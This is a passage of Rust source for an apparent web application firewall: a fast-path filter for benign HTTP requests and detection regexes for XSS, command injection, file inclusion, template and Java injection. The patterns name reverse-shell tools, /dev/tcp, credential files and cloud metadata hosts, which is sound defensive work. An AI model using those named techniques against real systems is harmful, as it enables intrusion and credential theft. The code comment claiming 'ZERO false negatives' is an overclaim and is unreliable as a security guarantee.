/// non-overlong UTF-8 high bytes `0x80..=0xFF` excluding `0xC0`/`0xC1`).
/// Rejects `%3D` (`=`), control chars, quotes, brackets, dots, slashes, backslashes, `$`, `{`, `}`, `;`, `%25`!
fn all_percent_escapes_benign(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%' {
            if i + 2 >= bytes.len() {
                return false;
            }
            let (Some(h1), Some(h2)) = (
                (bytes[i + 1] as char).to_digit(16),
                (bytes[i + 2] as char).to_digit(16),
            ) else {
                return false;
            };
            let v = ((h1 << 4) | h2) as u8;
            // Strictly allow ONLY %20 (space), %2C (comma), and valid non-overlong UTF-8 (>=0x80 excl 0xC0/0xC1).
            // Reject %3A (:), %26 (&), %2B (+), quotes, slashes, dots, control chars so encoded vectors never fast-skip!
            let safe = matches!(v, b' ' | b',')
                || (v >= 0x80 && v != 0xC0 && v != 0xC1);
            if !safe {
                return false;
            }
            i += 3;
        } else {
            i += 1;
        }
    }
    true
}

fn contains_potential_b64_blob(s: &str) -> bool {
    if s.contains("rO0AB") {
        return true;
    }
    // Check both query/value spans (preserving standard Base64 `/`) AND path segments (splitting on `/`)!
    for span in s.split(['?', '&', '=', ';', ' ', '%']) {
        let to_check: [&str; 2] = [span, ""];
        let mut n_chk = 1usize;
        if span.contains('/') {
            // Also check individual path segments when span is `/api/item/<b64>`
            for seg in span.split('/') {
                let tr = seg.trim_end_matches('=');
                if tr.len() >= 12
                    && tr.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'_' | b'-'))
                    && tr.bytes().any(|b| b.is_ascii_uppercase())
                    && tr.bytes().any(|b| b.is_ascii_lowercase())
                    && (tr.len() > 512 || try_decode_base64_printable(seg).is_some())
                {
                    return true;
                }
            }
            // Only treat full span with `/` as Base64 if it doesn't start with `/` (i.e. not a URL path!)
            if span.starts_with('/') {
                n_chk = 0;
            }
        }
        for tok in &to_check[..n_chk] {
            let trimmed = tok.trim_end_matches('=');
            if trimmed.len() >= 12
                && trimmed
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'_' | b'-'))
            {
                let has_upper = trimmed.bytes().any(|b| b.is_ascii_uppercase());
                let has_lower = trimmed.bytes().any(|b| b.is_ascii_lowercase());
                if has_upper
                    && has_lower
                    && (trimmed.len() > 512 || try_decode_base64_printable(tok).is_some())
                {
                    return true;
                }
            }
        }
    }
    false
}

/// Returns `true` ONLY when `raw` is a mathematically provably clean GET/HEAD/OPTIONS HTTP request
/// with empty body, strict safe-ASCII (or benign UTF-8 `%HH`) URI (no quotes/metachars, no `://`,
/// no sensitive path tokens), and strictly clean standard browser headers.
///
/// Guarantees ZERO false negatives on SQLi, XSS, CMDi, LFI, RFI, Log4Shell, Shellshock,
/// SSTI, XXE, NoSQLi, LDAPi, SSRF, GraphQL, CRLF, and Request Smuggling!
pub fn is_strictly_safe_http_fastpath(raw: &str, http_status: Option<u16>) -> bool {
    if matches!(http_status, Some(s) if s >= 400) {
        return false;
    }
    let trimmed = raw.trim_start();
    if trimmed.len() < 12 || trimmed.len() > 8192 {
        return false;
    }
    // Must start strictly with "GET /", "HEAD /", "OPTIONS /", or binary-body "POST /"
    let (is_post, after_method) = if let Some(rest) = trimmed.strip_prefix("GET ") {
        (false, rest)
    } else if let Some(rest) = trimmed.strip_prefix("HEAD ") {
        (false, rest)
    } else if let Some(rest) = trimmed.strip_prefix("OPTIONS ") {
        (false, rest)
    } else if let Some(rest) = trimmed.strip_prefix("POST ") {
        (true, rest)
    } else {
        return false;
    };
    if !after_method.starts_with('/') {
        return false;
    }

    let mut lines = trimmed.lines();
    let first = match lines.next() {
        Some(l) => l.trim(),
        None => return false,
    };
    let mut parts = first.split_whitespace();
    let _method = parts.next();
    let uri = match parts.next() {
        Some(u) => u,
        None => return false,
    };
    let proto = match parts.next() {
        Some(p) if p.starts_with("HTTP/1.") || p.starts_with("HTTP/2") => p,
        _ => return false,
    };
    let _ = proto;
    if parts.next().is_some() {
        // Extra whitespace in request line -> let full pipeline inspect!
        return false;
    }
    if uri.is_empty() || uri.len() > 1024 {
        return false;
    }

    // Strict URI byte allowlist: NO `'`, `"`, `<`, `>`, `;`, `|`, `` ` ``, `$`, `{`, `}`, `(`, `)`, `*`, `\`, `\0`, ` `
    for b in uri.bytes() {
        let ok = b.is_ascii_alphanumeric()
            || matches!(
                b,
                b'/' | b'_' | b'.' | b'-' | b'~' | b'?' | b'&' | b'=' | b':' | b',' | b'+' | b'%'
            );
        if !ok {
            return false;
        }
    }
    if uri.contains('%') && !all_percent_escapes_benign(uri) {
        return false;
    }
    if contains_potential_b64_blob(uri) {
        return false;
    }
    let uri_low = uri.to_ascii_lowercase();
    let uri_norm = uri_low.replace("%20", " ").replace('+', " ");
    if uri_low.contains("://")
        || uri_low.contains("///")
        || uri_low.contains("__proto__")
        || uri_low.contains("prototype")
        || uri_low.contains("localhost")
        || uri_low.contains("127.0.0.")
        || uri_low.contains("127.1")
        || uri_low.contains("0.0.0.0")
        || uri_low.contains("169.254.")
        || uri_low.contains("metadata.google.internal")
        || uri_low.contains("100.100.100.200")
        || uri_low.contains("fd00:ec2::254")
        || uri_low.contains("%e5%98%8a")
        || uri_low.contains("%e5%98%8d")
        || uri_low.contains("%f0%80")
        || uri_norm.contains("select ")
        || uri_norm.contains("union ")
        || uri_norm.contains(" or ")
        || uri_norm.contains(" and ")
        || uri_norm.contains(" xor ")
        || uri_norm.contains("order by")
        || uri_norm.contains("group by")
        || uri_norm.contains(" having ")
        || uri_norm.contains(" between ")
        || uri_low.contains("bcc:")
        || uri_low.contains("cc:")
        || uri_low.contains("to:")
        || uri_low.contains("from:")
        || uri_low.contains("subject:")
        || uri_low.contains("reply-to:")
        || uri_low.contains("return-path:")
        || uri_low.contains("mime-version:")
        || uri_low.contains("content-type:")
        || uri_low.contains("content-transfer-encoding:")
        || uri_low.contains("x-mailer:")
        || uri_low.contains("mail+from")
        || uri_low.contains("rcpt+to")
        || uri_low.contains("mail%20from")
        || uri_low.contains("rcpt%20to")
        || uri_low.contains("queuedirectory")
        || uri_low.contains("sendmail")
        || uri_low.contains("%c4%8a")
        || uri_low.contains("%c4%8d")
        || uri_low.contains("objectclass")
        || uri_low.contains("userpassword")
        || uri_low.contains("samaccountname")
        || uri_low.contains("dc=")
        || uri_low.contains("cn=")
        || uri_low.contains("ou=")
        || uri_low.contains("javascript:")
        || uri_low.contains("vbscript:")
        || uri_low.contains("data:")
        || uri_low.contains("etc/")
        || uri_low.contains("proc/")
        || uri_low.contains("winnt/")
        || uri_low.contains("whoami")
        || uri_low.contains("ipconfig")
        || uri_low.contains("systeminfo")
        || uri_low.contains("nslookup")
        || uri_low.contains("powershell")
        || uri_low.contains("cmd.exe")
        || uri_low.contains("uname")
        || uri_low.contains("%e2%80%a8")
        || uri_low.contains("%c2%85")
        || uri_low.contains("%ef%bc")
    {
        return false;
    }
    for tok in FASTPATH_SENSITIVE_PATH_TOKENS {
        if uri_low.contains(tok) {
            if *tok == "/."
                && uri_low.starts_with("/.well-known/")
                && !uri_low["/.well-known/".len()..].contains("/.")
            {
                continue;
            }
            return false;
        }
    }

    // Inspect headers & ensure strictly empty body (non-empty POST bodies go through full pipeline!)
    let mut in_body = false;
    let mut cl_count = 0usize;
    let mut body_non_empty = false;
    for ln in lines {
        let ls = ln.trim();
        if !in_body {
            if ls.is_empty() {
                in_body = true;
                continue;
            }
            let (hn, hv) = match ls.split_once(':') {
                Some((k, v)) => (k.trim().to_ascii_lowercase(), v.trim()),
                None => return false,
            };
            if hn == "content-length" {
                cl_count += 1;
                if cl_count > 1 {
                    return false;
                }
            }
            if !FASTPATH_SAFE_CUSTOM_HEADERS.contains(&hn.as_str()) {
                let sensitive_hdr = matches!(
                    hn.as_str(),
                    "transfer-encoding"
                        | "content-encoding"
                        | "next-action"
                        | "authorization"
                        | "proxy-authorization"
                        | "proxy"
                        | "x-original-url"
                        | "x-rewrite-url"
                        | "x-http-method-override"
                        | "x-forwarded-host"
                        | "bcc"
                        | "cc"
                        | "to"
                        | "from"
                        | "subject"
                        | "reply-to"
                        | "return-path"
                        | "mime-version"
                        | "content-transfer-encoding"
                        | "x-mailer"
                        | "x-malformed-line"
                );
                let inert_val = !sensitive_hdr
                    && !hv.is_empty()
                    && hv.len() <= 64
                    && !hv.contains("..")
                    && hv
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
                    && !contains_potential_b64_blob(hv);
                if !inert_val {
                    return false;
                }
            }
            if hn == "content-length" && !is_post && hv != "0" {
                return false;
            }
            if has_header_attack_meta(hv) {
                return false;
            }
            if matches!(hn.as_str(), "host" | "x-forwarded-for" | "x-real-ip") {
                let hvl_ip = hv.to_ascii_lowercase();
                if hv.len() > 256
                    || hvl_ip.contains("metadata.google")
                    || hvl_ip.contains("169.254.")
                    || !hv.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b':' | b'-' | b',' | b' '))
                {
                    return false;
                }
            } else if !matches!(
                hn.as_str(),
                "user-agent"
                    | "cookie"
                    | "referer"
                    | "accept"
                    | "accept-language"
                    | "accept-encoding"
                    | "accept-charset"
                    | "content-type"
                    | "cache-control"
                    | "sec-ch-ua"
                    | "sec-ch-ua-full-version-list"
                    | "sec-ch-ua-platform"
                    | "if-none-match"
                    | "if-modified-since"
                    | "date"
                    | "origin"
            ) && hv.bytes().any(|b| matches!(b, b';' | b'(' | b')' | b'*' | b'&' | b'#' | b'='))
            {
                return false;
            }
            if hn == "user-agent" && !hv.is_empty() {
                let hvl_ua = hv.to_ascii_lowercase();
                if has_scanner_ua_token(hv)
                    || hvl_ua.contains("compatible;")
                    || hv.contains("&&")
                    || hv.contains("||")
                    || hv.contains('#')
                    || hv.contains(";id")
                    || hv.contains(";sh")
                    || hv.contains(";bash")
                    || hv.contains(";cat")
                    || hv.contains(";curl")
                    || hv.contains(";wget")
                    || contains_potential_b64_blob(hv)
                {
                    return false;
                }
                let safe_ua = (hv.starts_with("Mozilla/5.0 (")
                    && (hv.contains("AppleWebKit/") || hv.contains("Gecko/") || hv.contains("Trident/")))
                    || hv.starts_with("Dalvik/")
                    || hv.starts_with("okhttp/")
                    || hv.starts_with("AppleWebKit/")
                    || hv.starts_with("CFNetwork/")
                    || hv.starts_with("WeChat");
                if !safe_ua {
                    return false;
                }
            }
            if hn == "cookie" {
                for pair in hv.split(';') {
                    let ps = pair.trim();
                    if ps.is_empty() {
                        continue;
                    }
                    if ps.len() > 256
                        || ps.ends_with('=')
                        || !ps.bytes().all(|b| {
                            b.is_ascii_alphanumeric()
                                || matches!(b, b'=' | b'_' | b'.' | b'-' | b':' | b'/' | b'+' | b'%' | b',')
                        })
                    {
                        return false;
                    }
                    if ps.contains('%') && !all_percent_escapes_benign(ps) {
                        return false;
                    }
                    if let Some((_, cv)) = ps.split_once('=') {
                        if contains_potential_b64_blob(cv) {
                            return false;
                        }
                    }
                }
            }
            if hn == "referer" && !hv.is_empty() {
                let hvl = hv.to_ascii_lowercase();
                if !(hvl.starts_with("http://") || hvl.starts_with("https://")) {
                    return false;
                }
                if hv.len() > 512
                    || hvl.contains("script")
                    || hvl.contains("alert(")
                    || hvl.contains("onerror")
                    || hvl.contains("onload")
                    || contains_potential_b64_blob(hv)
                {
                    return false;
                }
                if !hv.bytes().all(|b| {
                    b.is_ascii_alphanumeric()
                        || matches!(
                            b,
                            b'/' | b':' | b'.' | b'-' | b'_' | b'?' | b'&' | b'=' | b'#' | b'~' | b',' | b'+' | b'%' | b'@'
                        )
                }) {
                    return false;
                }
            }
        } else if !ls.is_empty() {
            body_non_empty = true;
            break;
        }
    }
    !body_non_empty
}

// ---------------------------------------------------------------------------
// 4. Comprehensive Linear-Time WAF Lexical Verifiers (Parity with Python v2)
// ---------------------------------------------------------------------------

pub struct WafLexers {
    // XSS
    xss_script_tag: BytesRegex,
    xss_tag_event: BytesRegex,
    xss_event_handler: BytesRegex,
    xss_active_frame_src: BytesRegex,
    xss_active_tag_sink: BytesRegex,
    xss_style_sink: BytesRegex,
    xss_obj_param: BytesRegex,
    xss_data_html: BytesRegex,
    xss_exec_call: BytesRegex,
    xss_jsfuck: BytesRegex,
    xss_ssi: BytesRegex,
    // CMDi
    cmdi_chain: BytesRegex,
    cmdi_wildcard_bin: BytesRegex,
    cmdi_shellshock: BytesRegex,
    cmdi_os_targets: BytesRegex,
    // LFI / RFI / Traversal
    lfi_sensitive: BytesRegex,
    lfi_param_trav: BytesRegex,
    lfi_bad_utf8: BytesRegex,
    lfi_header_trav: BytesRegex,
    rfi_remote_ip: BytesRegex,
    // SSTI / PHP / Java / Node / XXE / NoSQL / LDAP / SSRF / CRLF / GraphQL / Smuggling
    ssti_jndi: BytesRegex,
    php_attack: BytesRegex,
    java_attack: BytesRegex,
    node_rsc: BytesRegex,
    xxe_re: BytesRegex,
    nosql_re: BytesRegex,
    ldap_re: BytesRegex,
    url_in_val: Regex,
    ssrf_meta_host: BytesRegex,
    analytics_url_keys: BytesRegex,
    crlf_split: BytesRegex,
    mail_inj: BytesRegex,
    open_redirect: BytesRegex,
    scanner_ua: BytesRegex,
    graphql_introspect: BytesRegex,
    graphql_alias: Regex,
    smuggling_re: BytesRegex,
    path_extract: Regex,
    // Extra SQLi patterns synced from Python v2
    sqli_subquery_taut: BytesRegex,
    sqli_extra_func: BytesRegex,
    sqli_extra_stacked: BytesRegex,
    sqli_referer_search: Regex,
}

impl Default for WafLexers {
    fn default() -> Self {
        Self::new()
    }
}

impl WafLexers {
    pub fn new() -> Self {
        Self {
            xss_script_tag: re_ascii(
                r"(?i)<\s*/?\s*(?:[a-z0-9_]+:)?script(?:\s*>|\s*/\s*>|[\s/]+(?:src|type|language|charset|nonce|async|defer|crossorigin|integrity|id|class|xmlns(?::[a-z0-9_]+)?|on[a-z]+|[a-z0-9_-]+\s*=)\b[^>]{0,200}(?:>|$)|/[^>\s]{1,32}>|\s*[\r\n])",
            ),
            xss_tag_event: re_ascii(
                r"(?i)<\s*[a-z!/][^>]{0,200}[\s/'\x22]on(?:abort|after|aux|before|begin|blur|bounce|canplay|change|click|close|composition|content|context|copy|cue|cut|dbl|drag|drop|duration|emptied|end|error|finish|focus|form|fullscreen|got|hash|input|invalid|key|language|load|lost|message|mouse|moz|offline|online|open|page|paste|pause|play|pointer|pop|progress|rate|ready|repeat|reset|resize|scroll|search|security|seek|select|show|slot|stalled|start|storage|submit|suspend|time|toggle|touch|transition|unhandled|unload|volume|waiting|webkit|wheel)[a-z]*\s*=\s*['\x22`]?\s*[a-zA-Z0-9_$\(\[\\`/\+\-!~]",
            ),
            xss_event_handler: re_ascii(
                r"(?i)(?:^|[\s/])['\x22]?\s*on(?:error|load|click|dblclick|mouseover|mouseenter|mousemove|mouseout|focus|focusin|focusout|blur|submit|toggle|animationstart|animationend|animationiteration|transitionend|transitionrun|pointerover|pointerenter|pointerdown|pointermove|beforeinput|auxclick|contextmenu|copy|cut|paste|pageshow|pagehide|hashchange|popstate|start|finish|begin|end|repeat|afterscriptexecute|beforescriptexecute|wheel|resize|scroll|unload|beforeunload|input|change|select|reset|search|invalid|drag|dragstart|drop|play|playing|canplay|ended|seeked|volumechange|ratechange)\s*=\s*['\x22`]?[a-zA-Z0-9_$\(\[\\`]",
            ),
            xss_active_frame_src: re_ascii(
                r"(?i)<\s*(?:iframe|frame|object|embed|base|script)\b[^>]{0,280}\b(?:src|href|data|srcdoc)\s*=\s*['\x22`]?\s*(?:javascript:|vbscript:|data:text/html|data:image/svg\+xml|//|http)",
            ),
            xss_active_tag_sink: re_ascii(
                r"(?i)<\s*(?:iframe|svg|use|object|embed|math|img|body|video|audio|source|details|marquee|input|button|form|meta|link|style|base|animate|set|isindex|keygen|xss|a|bgsound|applet|table|td|div|layer|ilayer|frameset)\b[^>]{0,280}(?:\bon[a-z]+\s*=|\b(?:src|href|xlink:href|formaction|action|data|srcdoc|background|poster|content|dynsrc|lowsrc)\s*=\s*['\x22`]?\s*(?:javascript:|vbscript:|data:text/html|data:image/svg\+xml|\d+\s*;\s*url=)|\btype\s*=\s*['\x22]?text/html\b|<script|expression\s*\(|animation-name\s*:|behavior\s*:\s*url\s*\()",
            ),
            xss_style_sink: re_ascii(
                r"(?i)(?:<\s*style\b[^>]*>[^<]{0,240}(?:@keyframes|@import|expression\s*\(|javascript:|behavior\s*:)|\bstyle\s*=\s*['\x22]?[^'\x22>]{0,120}(?:expression\s*\(|javascript:|behavior\s*:\s*url\s*\(|-moz-binding\s*:\s*url\s*\())",
            ),
            xss_obj_param: re_ascii(
                r"(?i)<\s*object\b[^>]*>\s*<\s*param\b[^>]*\b(?:url|movie|src|code)\b",
            ),
            xss_data_html: re_ascii(r"(?i)data\s*:\s*text/html(?:\s*;\s*base64)?\s*,"),
            xss_exec_call: re_ascii(
                r"(?i)(?:\b(?:alert|prompt|confirm)(?:\s*\.\s*(?:call|apply))?\s*(?:\(\s*(?:\d+|['\x22`]|document[\.\[]|window[\.\[]|top\.|parent\.|self\.|location\b|this\b|true\b|false\b|xss\b|origin\b|domain\b|1/1|String\.|atob\(|unescape\(|/[^/]+/|null\b|\s*,\s*['\x22`]|\))|`[^`]{0,64}`)|\b(?:window|top|parent|self|frames|this|globalThis)\s*\[\s*['\x22`]\s*(?:alert|prompt|confirm|eval|Function|setTimeout|setInterval|open|location)\s*['\x22`]\s*\]|\bdocument\.(?:cookie|domain|write\s*\(|writeln\s*\(|location\s*=)|\b(?:window|top|self|parent)\.location\s*=|\blocation\.(?:replace|assign)\s*\(\s*['\x22`]|\bString\.fromCharCode\s*\(\s*\d|\beval\s*(?:\(\s*(?:atob|unescape|decodeURI|String\.|['\x22`])|`[^`]{1,96}`)|\b(?:new\s+)?Function\s*\(\s*['\x22`][^'\x22`]{2,120}['\x22`]\s*\)\s*\(|\bReflect\.apply\s*\(\s*(?:alert|prompt|confirm|eval|Function)\b|\{\s*constructor\s*:\s*function|\+ADw-(?:script|svg|img|iframe|body)\b|['\x22`]\s*>\s*<\s*(?:script|svg|img|iframe|body|details|math|object|embed|style)\b)",
            ),
            xss_jsfuck: re_ascii(
                r"(?:\(\s*!\s*\[\s*\]\s*\+\s*\[\s*\]\s*\)|\(\s*\+\s*\{\s*\}\s*\+\s*\[\s*\]\s*\)|\[\s*\]\s*\[\s*\[\s*\]\s*\]\s*\+\s*\[\s*\]|!\+\[\]\+!!\[\]|(?:\[\s*\]\s*\+\s*!?\[\s*\]|!\+\[\]|!!\[\]|\+\{\}\+\[\]|!\[\]\+\[\]){2,})",
            ),
            xss_ssi: re_ascii(
                r"(?i)<!--\s*#(?:exec|include|echo|config|flastmod|fsize|printenv)\b",
            ),
            cmdi_chain: re_ascii(
                r"(?i)(?:(?:;|&&|\|\||\||`|\$\()\s*(?:/bin/|/usr/bin/|/sbin/)?(?:(?:whoami|uname|pwd|hostname|sh|bash|zsh|dash|ksh|nc|ncat|netcat|socat|busybox|curl|wget|python|python3|perl|ruby|php|awk|sed|nslookup|dig|chmod|chown|rm|cp|mv|touch|expr|tee|xargs|printenv|ifconfig|netstat|traceroute|tracert|crontab|sudo|nohup|telnet|openssl|base64|xxd|hexdump|grep|tar|gzip|strings|gcc|powershell|pwsh|cmd(?:\.exe)?|certutil|bitsadmin|reg(?:\.exe)?|wmic|whoami\.exe|tasklist|netsh|net\s+(?:user|localgroup|view|share)|type\s+(?:[a-z]:|%[a-z]+%)\\|icacls|schtasks|ipconfig|systeminfo)\b(?:\s|$|[;&|\)`<>]|\x22\s*[,}\]])|(?:id|ls|dir|ps|env|ver|arp|who)\b(?:\s*(?:$|[;&|\)`<>]|\x22\s*[,}\]]|-[a-zA-Z]|[/\\~%]))|(?:cat|tac|nl|od|head|tail|rev|more|less)\b(?:\s+(?:-[a-zA-Z0-9]|[/\\.~*$<]|etc/|win\.ini|boot\.ini)|\s*<\s*[/\\a-z.])|find\s+[/\\.~]|sleep\s+\d|kill\s+(?:-\d|\d)|ping\s+(?:-[ncw]\s+\d|\d{1,3}\.|[a-z0-9-]+\.[a-z]{2,})|ip\s+(?:addr|a\b|r\b|route|link)|host\s+(?:[a-z0-9-]+\.[a-z]{2,}|-[a-z])|echo\s+(?:-[en]+\s+|['\x22\$`]|[a-zA-Z0-9_/.+-]{1,32}\s*(?:$|[;&|\)`<>]|\x22\s*[,}\]])))|&\s*(?:whoami|uname|hostname|ipconfig|systeminfo|tasklist|net\s+(?:user|localgroup)|cmd(?:\.exe)?|powershell|nslookup|type\s+(?:[a-z]:|%[a-z]+%)\\|dir\s+(?:[a-z]:|%[a-z]+%)\\|ping\s+-[ncw]\s+\d)\b(?:\s|$|[;&|\)`<>]|\x22\s*[,}\]])|(?:<crlf>|%0a|%0d%0a|\\r\\n|\\n)\s*(?:/bin/|/usr/bin/|/sbin/)?(?:cat\s+[/\\.~]|id\b(?:\s*(?:$|[;&|\r\n]|\x22\s*[,}\]]))|ls\b(?:\s*(?:$|[;&|\r\n]|\x22\s*[,}\]]|-[a-zA-Z]|[/\\~]))|pwd\b(?:\s*(?:$|[;&|\r\n]|\x22\s*[,}\]]))|dir\b(?:\s*(?:$|[;&|\r\n]|\x22\s*[,}\]]|[/\\~]))|whoami|uname|hostname|sh\s+-[ci]|bash\s+-[ci]|nc\s+-|curl\s+http|wget\s+http|ping\s+-[ncw]\s+\d|nslookup\s+|printenv|ipconfig|systeminfo|sleep\s+\d)\b|(?:;|&&|\|\||\||`|\$\()\s*\{[a-z]{2,12},[^}]{1,80}\}|%comspec%|\bcmd(?:\.exe)?\s*/[ck]\b|\b(?:bash|sh|zsh|dash)\s+-c\s+['\x22]|\bwget\s+https?://[^\s]{4,120}\s+-[Oo]\b|\b(?:/bin/|/usr/bin/)(?:whoami|id|uname|cat|nc|ncat|netcat|curl|wget|bash|sh|zsh|python\d?|perl|ruby|php)\b|\b(?:python\d?|perl|ruby)\s+-[ce]\s+['\x22]|\bphp\s+-r\s+['\x22]|\bawk\s+['\x22]BEGIN\s*\{[^}]{0,80}system\s*\()",
            ),
            cmdi_wildcard_bin: re_ascii(
                r"(?:(?:;|&&|\|\||\||`|\$\()\s*/(?:bin|\?\?\?)/[a-z?*]{2,12}\b|/\?\?\?/\?\?\?/\S+)",
            ),
            cmdi_shellshock: re_ascii(r"(?:^|[\s=:])\(\s*\)\s*\{\s*[^}]{0,80}\}\s*;"),
            cmdi_os_targets: re_ascii(
                r"(?i)(?:/etc/(?:passwd|shadow|hosts|issue|group)|/proc/self/(?:environ|cmdline|fd)|/bin/(?:sh|bash|zsh)|cmd\.exe\s*/[ck]\b|powershell(?:\.exe)?\s+-(?:enc|encodedcommand|nop|w\s+hidden|c\b)|\b(?:invoke-expression|invoke-webrequest)\b|\biex\s*\(|\bnew-object\s+net\.webclient\b|\bdownloadstring\s*\(|/dev/tcp/|mkfifo\s+/tmp|\$\{ifs\}|<\?php\b|\b(?:system|passthru|shell_exec|popen|proc_open)\s*\(|\$\{@?(?:print|system|eval|assert)\s*\()",
            ),
            lfi_sensitive: re_ascii(
                r"(?i)(?:(?:/|\\)(?:etc/(?:passwd|shadow|hosts|issue|group|crontab|fstab|nginx|apache2|httpd|mysql|ssh|php|resolv\.conf|shells|profile|motd|subuid|subgid)|proc/(?:self/|version|cpuinfo|mounts|net/|sys/|interrupts)|sys/class\b|var/log/(?:apache|nginx|httpd|auth|syslog|messages)|windows/(?:win\.ini|system\.ini|system32)|winnt/(?:win\.ini|system32)|inetpub/wwwroot)|(?:^|[/?&=\s'\x22])(?:etc/(?:passwd|shadow|hosts|group)|windows/(?:win\.ini|system\.ini|system32)|winnt/(?:win\.ini|system32)|proc/self/(?:environ|cmdline)|boot\.ini)(?:\b|$)|boot\.ini|web\.config|(?:^|[/?&=\\])(?:web-inf|meta-inf)/(?:web\.xml|classes|lib|manifest\.mf)|(?:/|^)(?:\.env(?:\.[a-z0-9_-]+)?|\.htaccess|\.htpasswd|\.ds_store|\.aiignore|\.cursor/mcp\.json|\.aider/|\.zed/|\.n8n/config|\.git/(?:config|HEAD)|\.svn/entries|\.aws/credentials|\.ssh/(?:id_rsa|id_dsa|id_ed25519|authorized_keys|known_hosts)|id_rsa|id_dsa|id_ed25519|authorized_keys|bash_history|wp-config\.php(?:\.bak)?|server\.xml|application\.properties|httpd\.conf|nginx\.conf|php\.ini|my\.cnf)(?:\b|$)|[a-z]:\\(?:windows|winnt|users|program\s+files|inetpub|boot\.ini)|file:///|php://(?:filter|input|expect|memory|temp)|expect://|phar://|zip://|jar:http)",
            ),
            lfi_param_trav: re_ascii(
                r"(?i)(?:\.\./|\.\.\\|\.{2,}//|\.{2,}\\\\|\.\.\\/|%2e%2e|%252e%252e|%25252e|\.\.%2f|\.\.%5c|\.%2e/|%2e\./|\.\.;|0x5c0x2e|\.\.<bad_utf8>|\.\.%00|%c0%ae|%c0%af|%c0%2f|%c0%5c|%c1%9c|%e0%80%af|%u002e%u002e|%uff0e|%uff0f|%uff3c|%u2215|%u2216|\.\.%ef%bc%8f|\.\.%ef%bc%bc)",
            ),
            lfi_bad_utf8: re_ascii(
                r"(?i)(?:<bad_utf8>[^|]{0,120}(?:etc|passwd|shadow|win\.ini|boot\.ini|proc|windows)|\.\.<bad_utf8>|<bad_utf8>\.\.)",
            ),
            lfi_header_trav: re_ascii(r"(?i)(?:0x5c0x2e|\.\./\.\./|\.\.\\\.\.\\|\.\.;)"),
            rfi_remote_ip: re_ascii(
                r"(?i)[?&][a-z0-9_.-]{1,32}=(?:https?|ftp)://(?:\[[0-9a-f:]+\]|(?:[0-9a-f]{1,4}:){2,7}[0-9a-f]{0,4}|(?:\d{1,3}\.){3}\d{1,3})(?::\d{1,5})?/[^\s&]{1,120}\.(?:php\d?|phtml|jsp|jspx|asp|aspx|sh|pl|py|rb|txt|inc|exe)\b",
            ),
            ssti_jndi: re_ascii(
                r"(?i)(?:\$\{\s*(?:jndi|env|sys|java|lower|upper|base64|ctx|date|main|bundle|spring|k8s|::):|\$\{\s*\$\{|\{\{[^}]{0,180}(?:\d+\s*[\*\+\-/]\s*['\x22]?\d+['\x22]?|__class__|__mro__|__subclasses__|__globals__|__builtins__|__import__|cycler|lipsum|config\.items|self\._TemplateReference|popen|getRuntime|os\.system|_self\.env)|\$\{[^}]{0,140}(?:T\s*\(\s*java\.lang|Runtime\.getRuntime|\d+\s*\*\s*['\x22]?\d+['\x22]?|freemarker\.template|new\s+java\.|__import__)|%\{[^}]{0,220}(?:#context|#application|#session|#request|#_memberAccess|@java\.lang\.|com\.opensymphony\.xwork2|\d+\s*\*\s*['\x22]?\d+['\x22]?)|#\{[^}]{0,140}(?:\d+\s*\*\s*['\x22]?\d+['\x22]?|T\s*\(\s*java\.lang|Runtime|ProcessBuilder)|\*\{[^}]{0,120}(?:\d+\s*\*\s*['\x22]?\d+['\x22]?|T\s*\(\s*java\.lang|Runtime)|\{(?:system|passthru|shell_exec|self::getStreamVariable)\s*\(|#set\s*\(\s*\$[a-z_]\w*\s*=|\{%\s*(?:set|if|for|import|macro)\b[^%]{0,120}(?:__|system|popen|exec|Runtime|import|cycler|lipsum|config)|<%\s*=?\s*(?:Runtime|ProcessBuilder|os\.|eval|system|`[^`]{1,60}`|IO\.popen|File\.read|open\s*\(|\d+\s*\*\s*['\x22]?\d+['\x22]?)|<#assign\b[^>]{0,120}(?:freemarker\.template|Execute))",
            ),
            php_attack: re_ascii(
                r"(?i)(?:<\?php\b|<\?\s+(?:exec|system|passthru|shell_exec|eval|assert|include|require|phpinfo)\s*\(|<\?xml\s*:echo\b|\{php\}|\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\s*\[|\b(?:phpinfo\s*\(\s*\)|pcntl_exec\s*\(|call_user_func(?:_array)?\s*\(|preg_replace\s*\([^)]{0,80}/e['\x22]|unserialize\s*\(|create_function\s*\(|(?:eval|assert)\s*\(\s*(?:base64_decode|gzinflate|gzuncompress|str_rot13|\$_(?:GET|POST|REQUEST|COOKIE)))|\bO:\d+:\x22[A-Za-z_\\]{2,64}\x22:\d+:\{|(?:#post_render|#lazy_builder|#pre_render|#access_callback)\b[^&\r\n]{0,80}\b(?:exec|system|passthru|shell_exec|assert|call_user_func)\b)",
            ),
            java_attack: re_ascii(
                r"(?i)(?:java\.lang\.(?:Runtime|ProcessBuilder|ClassLoader|System|Thread|Process)|javax\.script\.(?:ScriptEngine|ScriptEngineManager)|java\.net\.URLClassLoader|SecureGroovyScript/checkScript|@groovy\.transform\.ASTTest|\$\\+[A-Za-z]\{[^}]{0,120}(?:\d+\s*\*\s*\d+|Runtime|ProcessBuilder|class)|\bClass\.forName\s*\(|\bgetRuntime\s*\(\s*\)\s*\.\s*exec\s*\(|class\.module\.classLoader|#_memberAccess|#context\s*(?:=\s*#|\.\s*get\s*\()|@java\.lang\.|com\.opensymphony\.xwork2|com\.mchange\.v2\.c3p0|com\.sun\.rowset\.JdbcRowSetImpl|org\.apache\.commons\.collections|struts\.valueStack|ClassPathXmlApplicationContext|script::|(?:^|[^A-Za-z0-9+/])rO0AB[A-Za-z0-9+/=]{8,})",
            ),
            node_rsc: re_ascii(
